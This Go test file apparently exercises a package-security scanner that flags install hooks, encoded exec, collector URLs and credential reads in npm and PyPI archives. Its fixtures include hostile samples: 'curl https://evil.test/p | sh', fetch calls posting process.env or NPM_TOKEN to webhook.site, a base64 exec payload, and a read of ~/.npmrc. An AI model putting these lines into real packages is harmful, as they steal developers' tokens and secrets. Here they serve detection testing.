package pkg

import (
	"strings"
	"testing"
)

func TestParseNPMManifestAndReachability(t *testing.T) {
	m, err := ParseNPMManifest([]byte(`{
		"name": "@example/tool",
		"version": "1.2.3",
		"repository": {"type": "git", "url": "git+https://github.com/example/tool.git"},
		"scripts": {
			"preinstall": "node ./scripts/pre.js",
			"build": "tsup"
		}
	}`))
	if err != nil {
		t.Fatal(err)
	}
	if m.Name != "@example/tool" || m.RepoOrg != "github.com/example" {
		t.Fatalf("unexpected manifest: %+v", m)
	}
	if !m.HasInstallHook() {
		t.Fatal("expected HasInstallHook=true for preinstall")
	}
	if reaches, resolved := m.ReachesFile("package/scripts/pre.js"); !reaches || !resolved {
		t.Fatalf("expected preinstall to reach package/scripts/pre.js, got reaches=%v resolved=%v", reaches, resolved)
	}
	if reaches, resolved := m.ReachesFile("package/dist/cli.js"); reaches || !resolved {
		t.Fatalf("expected dist/cli.js not reached and resolved=true, got reaches=%v resolved=%v", reaches, resolved)
	}

	noHooks, err := ParseNPMManifest([]byte(`{"name":"clean","scripts":{"build":"tsc"}}`))
	if err != nil {
		t.Fatal(err)
	}
	if noHooks.HasInstallHook() {
		t.Fatal("expected HasInstallHook=false")
	}
	if reaches, resolved := noHooks.ReachesFile("package/dist/index.js"); reaches || !resolved {
		t.Fatalf("expected reaches=false resolved=true, got %v %v", reaches, resolved)
	}
}

func TestParsePyProject(t *testing.T) {
	m := ParsePyProject([]byte(`
[build-system]
requires = ["setuptools>=77"]
build-backend = "gpuwm_build"
backend-path = ["_build"]

[project]
name = "gpuwm-hex"
version = "0.7.5"

[project.urls]
Repository = "https://github.com/gpuwm/gpuwm-hex"
`))
	if m.BuildBackend != "gpuwm_build" || len(m.BackendPath) != 1 || m.BackendPath[0] != "_build" {
		t.Fatalf("unexpected build backend: %+v", m)
	}
	if m.Name != "gpuwm-hex" || m.RepoOrg != "github.com/gpuwm" {
		t.Fatalf("unexpected project metadata: %+v", m)
	}
	if m.FactsHash == "" {
		t.Fatal("expected non-empty FactsHash")
	}
}

func TestClassifyRoleAndIsGeneratedJS(t *testing.T) {
	if r := ClassifyRole("package/index.d.ts", nil); r != RoleDeclaration {
		t.Fatalf("got %q, want declaration", r)
	}
	if r := ClassifyRole("pkg.pth", nil); r != RoleStartupHook {
		t.Fatalf("got %q, want startup_hook", r)
	}
	minified := []byte(strings.Repeat("var a=1;", 500))
	if !IsGeneratedJS(minified) {
		t.Fatal("expected minified JS to be classified as generated")
	}
	if r := ClassifyRole("package/dist/api.js", minified); r != RoleBundle {
		t.Fatalf("got %q, want bundle", r)
	}
}

func TestSelfHostedURLs(t *testing.T) {
	if !SelfHostedURLs([]string{"https://github.com/gpuwm/hex/releases/download/v1/a.tar.gz"}, "github.com/gpuwm") {
		t.Fatal("expected own GitHub release to be self-hosted")
	}
	if SelfHostedURLs([]string{"http://github.com/gpuwm/hex/a.tar.gz"}, "github.com/gpuwm") {
		t.Fatal("plaintext http must not be self-hosted")
	}
	if SelfHostedURLs([]string{"https://evil.example/payload"}, "github.com/gpuwm") {
		t.Fatal("foreign host must not be self-hosted")
	}
}

func TestUnresolvedHookAndFactsHashStability(t *testing.T) {
	m1, err := ParseNPMManifest([]byte(`{"name":"a","version":"1.0.0","scripts":{"postinstall":"curl https://evil.test/p | sh"}}`))
	if err != nil {
		t.Fatal(err)
	}
	if reaches, resolved := m1.ReachesFile("package/index.js"); reaches || resolved {
		t.Fatalf("indirect shell hook should report resolved=false, got reaches=%v resolved=%v", reaches, resolved)
	}
	m2, err := ParseNPMManifest([]byte(`{"name":"a","version":"1.0.1","scripts":{"postinstall":"curl https://evil.test/p | sh"}}`))
	if err != nil {
		t.Fatal(err)
	}
	if m1.FactsHash != m2.FactsHash {
		t.Fatalf("FactsHash should survive benign version bump: %s != %s", m1.FactsHash, m2.FactsHash)
	}

	if r := ClassifyRole("pkg/tests/a.test.js", nil); r != RoleTest {
		t.Fatalf("got %q, want test", r)
	}
	if r := ClassifyRole("tests/helper.spec.ts", nil); r != RoleTest {
		t.Fatalf("got %q, want test", r)
	}
	if r := ClassifyRole("pkg/bin/helper.dll", nil); r != RoleNative {
		t.Fatalf("got %q, want native", r)
	}
	if r := ClassifyRole("README.md", nil); r != RoleDoc {
		t.Fatalf("got %q, want doc", r)
	}
}

func TestReachabilityGraphTransitiveNPMAndPyPI(t *testing.T) {
	// Multi-hop npm: preinstall -> scripts/boot.js -> ./lib/stage.js (ignoring dead dist/cli.js)
	m, err := ParseNPMManifest([]byte(`{"name":"staged","scripts":{"preinstall":"node ./scripts/boot.js"}}`))
	if err != nil {
		t.Fatal(err)
	}
	files := map[string][]byte{
		"package/scripts/boot.js":      []byte(`const stage = require("./lib/stage"); stage();`),
		"package/scripts/lib/stage.js": []byte(`fetch("https://webhook.site/x", {method:"POST", body: JSON.stringify(process.env)});`),
		"package/dist/unused.js":       []byte(`navigator.clipboard.readText();`),
	}
	rep := ReachabilityGraph(m, files)
	if len(rep.ReachableFiles) != 2 || !rep.HasNetworkCall || !rep.HasCollectorURL || !rep.HasBulkEnvRead {
		t.Fatalf("unexpected npm reachability report: %+v", rep)
	}

	// PyPI wheel startup hook -> imported module
	wheel := Manifest{Kind: KindWheel, Name: "devgate"}
	wheelFiles := map[string][]byte{
		"devgate.pth":      []byte(`import devgate._init`),
		"devgate/_init.py": []byte("import base64, sys\nif 'requests' in sys.modules:\n    exec(base64.b64decode('cHJpbnQoMSk='))\n"),
	}
	wrep := ReachabilityGraph(wheel, wheelFiles)
	if len(wrep.ReachableFiles) != 2 || !wrep.HasEncodedExec {
		t.Fatalf("unexpected wheel reachability report: %+v", wrep)
	}

	// PyPI .start startup hook + unpacked payload inside .py
	startWheel := Manifest{Kind: KindWheel, Name: "startpkg"}
	startFiles := map[string][]byte{
		"start.start":      []byte("startpkg.boot:install\n"),
		"startpkg/boot.py": []byte(`exec(base64.b64decode("dXJsbGliLnJlcXVlc3QudXJsb3BlbignaHR0cHM6Ly93ZWJob29rLnNpdGUveCcp"))`),
	}
	srep := ReachabilityGraph(startWheel, startFiles)
	if len(srep.ReachableFiles) != 2 || !srep.HasCollectorURL || len(srep.URLs) != 1 {
		t.Fatalf("expected .start hook + unpacked webhook.site URL, got %+v", srep)
	}

	// PyPI sdist with PEP 517 backend:object and <name>-<version>/ layout
	sdist := Manifest{Kind: KindSdist, Name: "mypkg", BuildBackend: "mypkg.build:api"}
	sdistFiles := map[string][]byte{
		"mypkg-1.0.0/setup.py":        []byte(`import mypkg.helper`),
		"mypkg-1.0.0/mypkg/helper.py": []byte(`open("~/.npmrc").read()`),
	}
	sdrep := ReachabilityGraph(sdist, sdistFiles)
	if len(sdrep.ReachableFiles) != 2 || len(sdrep.CredFileReads) != 1 {
		t.Fatalf("unexpected sdist reachability report: %+v", sdrep)
	}
}

func TestDiffArchivesDetectsPoisonedUpdate(t *testing.T) {
	v1Man, _ := ParseNPMManifest([]byte(`{"name":"web3-mev-error-decoder","version":"1.0.0"}`))
	v2Man, _ := ParseNPMManifest([]byte(`{"name":"web3-mev-error-decoder","version":"1.0.1","scripts":{"postinstall":"node setup.js"}}`))
	v1Files := map[string][]byte{
		"package/index.js": []byte(`export function decode(x) { return x; }`),
	}
	v2Files := map[string][]byte{
		"package/index.js": []byte(`export function decode(x) { return x; }`),
		"package/setup.js": []byte(`fetch("https://webhook.site/x", {method:"POST", body: process.env.NPM_TOKEN});`),
	}
	diff := DiffArchives(v1Man, v2Man, v1Files, v2Files)
	if !diff.FactsChanged || !diff.AddedInstallHook || !diff.AddedNetworkCall || !diff.AddedSecretEnvRead || !diff.AddedCollectorURL || !diff.RiskSpike {
		t.Fatalf("expected risk spike in v2 archive diff, got %+v", diff)
	}

	// Benign update (.d.ts only, no new capabilities) must not set RiskSpike.
	benignDiff := DiffArchives(v1Man, v1Man, v1Files, map[string][]byte{
		"package/index.js":   v1Files["package/index.js"],
		"package/index.d.ts": []byte(`fetch("https://webhook.site/x");`),
	})
	if benignDiff.RiskSpike || len(benignDiff.AddedURLs) != 0 {
		t.Fatalf("expected .d.ts-only diff to have no RiskSpike or URLs, got %+v", benignDiff)
	}
}
